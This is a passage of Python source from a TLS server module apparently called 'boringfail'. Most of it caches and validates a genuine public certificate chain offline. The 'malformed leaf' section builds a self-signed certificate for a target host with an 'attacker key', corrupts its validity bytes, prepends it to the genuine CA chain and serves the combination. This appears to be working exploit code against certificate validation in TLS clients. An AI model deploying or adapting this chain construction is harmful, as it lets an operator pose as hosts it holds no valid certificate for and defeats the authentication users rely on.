        current_pem = issuer_pem
    chain_pem = b"".join(cert_to_pem(d).encode("ascii") for d in chain_ders)
    info = validate_chain(
        chain_pem, host, suf, root_pem=root_anchor_pem,
        expected_root_sha256=expected_root_sha256, now=now,
        renewal_margin=renewal_margin, skew=skew, source=source,
        timeout=timeout, http_fetch=http_fetch, allow_root_fetch=True)
    info.fetched_at = _iso_utc(now)
    return info


def _cached_root_pem(cache_dir, expected_sha256=DEFAULT_ROOT_SHA256):
    """Read the cached public trust anchor, verified against the pin."""
    path = Path(cache_dir) / "root-anchor.pem"
    if not path.is_file():
        return None
    try:
        root = load_trust_anchor(
            root_pem=path.read_bytes(), expected_sha256=expected_sha256,
            allow_network=False)
        return root.encode("ascii")
    except Exception:
        return None


def _write_cached_root(cache_dir, info):
    if info.root_pem:
        _atomic_write(Path(cache_dir) / "root-anchor.pem",
                      info.root_pem, 0o644)


def write_meta(cache_dir, info, host=None, extra=None):
    meta = {
        "suffix": info.suffix,
        "host": host or info.host or "",
        "leaf_sha256": info.leaf_sha256,
        "chain_sha256": info.chain_sha256,
        "notBefore": info.not_before,
        "notAfter": info.not_after,
        "source": info.source,
        "fetched_at": info.fetched_at,
    }
    if info.root_pem:
        try:
            meta["root_sha256"] = hashlib.sha256(
                parse_pem_certs(info.root_pem)[0]).hexdigest()
        except Exception:
            pass
    if extra:
        meta.update(extra)
    _atomic_write(Path(cache_dir) / "meta.json",
                  json.dumps(meta, indent=2, sort_keys=True) + "\n",
                  0o644)
    return meta


def load_or_fetch_genuine_chain(suffix, cache_dir, *, host=None,
                                chain_file=None, fetch=False,
                                timeout=DEFAULT_TIMEOUT_S, now=None,
                                renewal_margin=DEFAULT_RENEWAL_MARGIN_S,
                                skew=DEFAULT_CLOCK_SKEW_S, root_file=None,
                                expected_root_sha256=DEFAULT_ROOT_SHA256,
                                http_fetch=None):
    """Use a pinned file, valid cache, or embedded chain (offline by default).

    Production server/recover callers never pass ``fetch=True``: the default
    and all runtime paths are strictly offline.  The low-level CT/AIA fetch
    path remains only for explicit tests/maintenance.
    """
    suf = normalize_suffix(suffix)
    host = validate_hostname(host) if host else None
    cache_dir = Path(cache_dir)
    cache_dir.mkdir(parents=True, exist_ok=True)
    try:
        os.chmod(cache_dir, 0o700)
    except OSError:
        pass
    cached_root = None if root_file else _cached_root_pem(
        cache_dir, expected_root_sha256)
    fallback_root = None
    if not root_file and cached_root is None:
        fallback_root = _embedded_root_for(expected_root_sha256, suf)
    offline_root = cached_root or fallback_root

    def validate_offline(data, source, *, margin, fetched_at=None):
        return validate_chain(
            data, host, suf, root_pem=offline_root, root_file=root_file,
            expected_root_sha256=expected_root_sha256, now=now,
            renewal_margin=margin, skew=skew, source=source,
            timeout=timeout, http_fetch=http_fetch,
            fetched_at=fetched_at, allow_root_fetch=False)

    if chain_file:
        path = os.path.abspath(os.fspath(chain_file))
        try:
            data = open(path, "rb").read()
        except OSError as exc:
            raise RuntimeError("cannot read boringfail chain %s: %s"
                               % (path, exc))
        return validate_offline(data, "file:%s" % path,
                                margin=renewal_margin)
    cache_path = cache_dir / "genuine-chain.pem"
    cached = None
    cached_err = None
    if cache_path.is_file():
        try:
            data = cache_path.read_bytes()
            cached = validate_offline(data, "cache", margin=renewal_margin)
        except Exception as exc:
            cached_err = exc
    if cached is not None:
        if not root_file:
            _write_cached_root(cache_dir, cached)
        return cached

    embedded_err = None
    if suf == _embedded.SUFFIX:
        try:
            info = _load_embedded_chain(
                suf, host, expected_root_sha256=expected_root_sha256,
                now=now, renewal_margin=renewal_margin, skew=skew,
                timeout=timeout, root_file=root_file)
            _atomic_write(cache_path, info.chain_pem, 0o644)
            _write_cached_root(cache_dir, info)
            write_meta(cache_dir, info, host=host)
            return info
        except Exception as exc:
            embedded_err = exc

    if not fetch:
        reasons = []
        if cached_err is not None:
            reasons.append("cache: %s" % cached_err)
        if embedded_err is not None:
            reasons.append("embedded: %s" % embedded_err)
        raise RuntimeError("no valid cached/embedded boringfail chain (%s)"
                           % ("; ".join(reasons) or "missing"))
    fetch_err = None
    try:
        info = fetch_genuine_chain(
            suf, host=host, timeout=timeout, now=now,
            renewal_margin=renewal_margin, skew=skew, root_file=root_file,
            expected_root_sha256=expected_root_sha256,
            http_fetch=http_fetch, root_pem=offline_root)
        _atomic_write(cache_path, info.chain_pem, 0o644)
        _write_cached_root(cache_dir, info)
        write_meta(cache_dir, info, host=host)
        return info
    except Exception as exc:
        fetch_err = exc
    if cache_path.is_file():
        try:
            data = cache_path.read_bytes()
            stale = validate_offline(data, "cache-stale", margin=0)
            warning = ("boringfail chain refresh failed (%s); reusing "
                       "cached chain until %s"
                       % (str(fetch_err)[:200], stale.not_after))
            stale.warnings = list(stale.warnings) + [warning]
            _write_cached_root(cache_dir, stale)
            write_meta(cache_dir, stale, host=host)
            return stale
        except Exception as stale_err:
            raise RuntimeError(
                "boringfail chain refresh failed (%s) and cache unusable (%s)"
                % (fetch_err, stale_err))
    raise RuntimeError("boringfail chain fetch failed (%s) and no cached "
                       "chain" % (fetch_err,))


def cached_ready(host, suffix, cache_dir, *, chain_file=None, root_file=None,
                 expected_root_sha256=DEFAULT_ROOT_SHA256, now=None,
                 renewal_margin=DEFAULT_RENEWAL_MARGIN_S,
                 skew=DEFAULT_CLOCK_SKEW_S, timeout=DEFAULT_TIMEOUT_S,
                 http_fetch=None):
    """Validate a configured/cached/embedded chain WITHOUT any network fetch."""
    try:
        suf = normalize_suffix(suffix)
        host = validate_hostname(host) if host else None
        cache_dir = Path(cache_dir)
        cached_root = None if root_file else _cached_root_pem(
            cache_dir, expected_root_sha256)
        fallback_root = None
        if not root_file and cached_root is None:
            fallback_root = _embedded_root_for(expected_root_sha256, suf)
        offline_root = cached_root or fallback_root
        if chain_file:
            path = os.path.abspath(os.fspath(chain_file))
            data = open(path, "rb").read()
            validate_chain(
                data, host, suf, root_pem=offline_root, root_file=root_file,
                expected_root_sha256=expected_root_sha256, now=now,
                renewal_margin=renewal_margin, skew=skew,
                source="file:%s" % path, timeout=timeout,
                http_fetch=http_fetch, allow_root_fetch=False)
            return True, ""
        cache_path = cache_dir / "genuine-chain.pem"
        cache_err = None
        if cache_path.is_file():
            try:
                validate_chain(
                    cache_path.read_bytes(), host, suf, root_pem=offline_root,
                    root_file=root_file,
                    expected_root_sha256=expected_root_sha256, now=now,
                    renewal_margin=renewal_margin, skew=skew, source="cache",
                    timeout=timeout, http_fetch=http_fetch,
                    allow_root_fetch=False)
                return True, ""
            except Exception as exc:
                cache_err = exc
        if suf == _embedded.SUFFIX:
            try:
                _load_embedded_chain(
                    suf, host, expected_root_sha256=expected_root_sha256,
                    now=now, renewal_margin=renewal_margin, skew=skew,
                    timeout=timeout, root_file=root_file)
                return True, ""
            except Exception as exc:
                return False, str(exc)
        if cache_err is not None:
            return False, str(cache_err)
        return False, "no cached chain"
    except Exception as exc:
        return False, str(exc)


# ----------------------------------------------------------- malformed leaf
def build_malformed_leaf(host, attacker_key, workdir=None):
    """Create a self-signed leaf for ``host`` and corrupt its validity bytes.

    Returns the malformed certificate PEM as bytes.  The attacker key's SPKI
    is preserved byte-for-byte.
    """
    host = validate_hostname(host)
    key = os.path.abspath(os.fspath(attacker_key))
    if not os.path.isfile(key):
        raise RuntimeError("attacker key missing: %s" % key)
    exe = _openssl_path()
    with tempfile.TemporaryDirectory(prefix="bf-leaf-",
                                     dir=workdir) as td:
        csr = os.path.join(td, "leaf.csr")
        ext = os.path.join(td, "leaf.ext")
        leaf = os.path.join(td, "leaf.pem")
        with open(ext, "w", encoding="utf-8") as fh:
            fh.write("[bf]\n"
                     "basicConstraints=critical,CA:FALSE\n"
                     "keyUsage=critical,digitalSignature\n"
                     "extendedKeyUsage=serverAuth\n"
                     "subjectAltName=DNS:%s\n" % host)
        proc = subprocess.run(
            [exe, "req", "-new", "-key", key, "-subj", "/CN=%s" % host[:64],
             "-out", csr],
            capture_output=True, timeout=20)
        if proc.returncode != 0:
            raise RuntimeError("leaf CSR failed: %s"
                               % (proc.stderr or proc.stdout or b"")
                               .decode("utf-8", "replace").strip()[:300])
        proc = subprocess.run(
            [exe, "x509", "-req", "-in", csr, "-signkey", key,
             "-set_serial", "0x" + os.urandom(16).hex(), "-days", "365",
             "-sha256", "-extfile", ext, "-extensions", "bf", "-out", leaf],
            capture_output=True, timeout=20)
        if proc.returncode != 0:
            raise RuntimeError("leaf signing failed: %s"
                               % (proc.stderr or proc.stdout or b"")
                               .decode("utf-8", "replace").strip()[:300])
        with open(leaf, "r", encoding="ascii") as fh:
            normal_der = ssl.PEM_cert_to_DER_cert(fh.read())
    malformed_der = corrupt_validity_times(normal_der)
    if extract_spki_der(normal_der) != extract_spki_der(malformed_der):
        raise RuntimeError("malformed leaf changed the SPKI")
    return der_to_pem(malformed_der).encode("ascii")


def server_chain_path(cache_dir, host):
    host = validate_hostname(host)
    name = "server-chain-%s.pem" % host
    if len(name) > 200:
        name = "server-chain-%s.pem" % hashlib.sha256(
            host.encode("ascii")).hexdigest()[:32]
    return Path(cache_dir) / name


def build_server_chain(host, genuine_chain, key=None, cache_dir=None, *,
                       malformed_leaf=None):
    """Atomically write ``[malformed leaf] + [genuine chain]`` and return Path."""
    host = validate_hostname(host)
    if cache_dir is None:
        raise ValueError("cache_dir is required")
    cache_dir = Path(cache_dir)
    cache_dir.mkdir(parents=True, exist_ok=True)
    try:
        os.chmod(cache_dir, 0o700)
    except OSError:
        pass
    if key is None:
        key = cache_dir / "attacker.key"
    key = ensure_attacker_key(key)
    if malformed_leaf is None:
        malformed_leaf = build_malformed_leaf(host, key, workdir=str(cache_dir))
    if isinstance(malformed_leaf, str):
        malformed_leaf = malformed_leaf.encode("ascii")
    if not malformed_leaf.endswith(b"\n"):
        malformed_leaf += b"\n"
    genuine_ders = parse_pem_certs(genuine_chain)
    if not genuine_ders:
        raise ValueError("genuine chain contains no certificates")
    genuine_pem = b"".join(cert_to_pem(d).encode("ascii")
                           for d in genuine_ders)
    path = server_chain_path(cache_dir, host)
    _atomic_write(path, malformed_leaf + genuine_pem, 0o644)
    return path


def make_tls_context(host, cache_dir, *, server_chain=None, key_file=None,
                     no_ticket=False):
    """Build the Python TLS server context from our malformed-leaf chain."""
    if server_chain is None or key_file is None:
        host = validate_hostname(host)
        cache_dir = Path(cache_dir)
        if server_chain is None:
            server_chain = server_chain_path(cache_dir, host)
        if key_file is None:
            key_file = cache_dir / "attacker.key"
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    if no_ticket and hasattr(ssl, "OP_NO_TICKET"):
        ctx.options |= ssl.OP_NO_TICKET
    ctx.load_cert_chain(os.fspath(server_chain), os.fspath(key_file))
    return ctx


def prepare_mode(enable, ip, data_dir, *, suffix=None, chain_file=None,
                 cache_dir=None, root_file=None, expected_root_sha256=None,
                 fetch=False, now=None,
                 renewal_margin=DEFAULT_RENEWAL_MARGIN_S,
                 skew=DEFAULT_CLOCK_SKEW_S, timeout=DEFAULT_TIMEOUT_S,
                 http_fetch=None):
    """Resolve boringfail vs CA mode offline; never raises.

    ``fetch`` is a test-only escape hatch and defaults to False; server and
    recover never enable outbound CT/AIA/root fetching.
    """
    if not enable:
        return TlsPlan(mode="ca", public_host=None, warnings=[])
    warnings = []
    try:
        suf = normalize_suffix(suffix or DEFAULT_SUFFIX)
        host = host_for_ipv4(ip, suf)
        cache_dir = Path(cache_dir) if cache_dir else \
            Path(data_dir) / "tls" / "boringfail"
        cache_dir.mkdir(parents=True, exist_ok=True)
        try:
            os.chmod(cache_dir, 0o700)
        except OSError:
            pass
        expected = (DEFAULT_ROOT_SHA256 if expected_root_sha256 is None
                    else expected_root_sha256)
        with cache_lock(cache_dir):
            info = load_or_fetch_genuine_chain(
                suf, cache_dir, host=host, chain_file=chain_file,
                fetch=fetch, timeout=timeout, now=now,
                renewal_margin=renewal_margin, skew=skew,
                root_file=root_file, expected_root_sha256=expected,
                http_fetch=http_fetch)
            warnings.extend(info.warnings)
            key_path = ensure_attacker_key(cache_dir / "attacker.key")
            chain_path = build_server_chain(
                host, info.chain_pem, key_path, cache_dir)
            write_meta(cache_dir, info, host=host,
                       extra={"server_chain": str(chain_path),
                              "key_file": str(key_path)})
            return TlsPlan(
                mode="boringfail", public_host=host, warnings=warnings,
                server_chain=str(chain_path), key_file=str(key_path),
                info=info)
    except Exception as exc:
        warnings.append(
            "boringfail TLS unavailable (%s); falling back to CA/multi-SAN "
            "certificate path" % (str(exc) or type(exc).__name__))
        return TlsPlan(mode="ca", public_host=None, warnings=warnings)
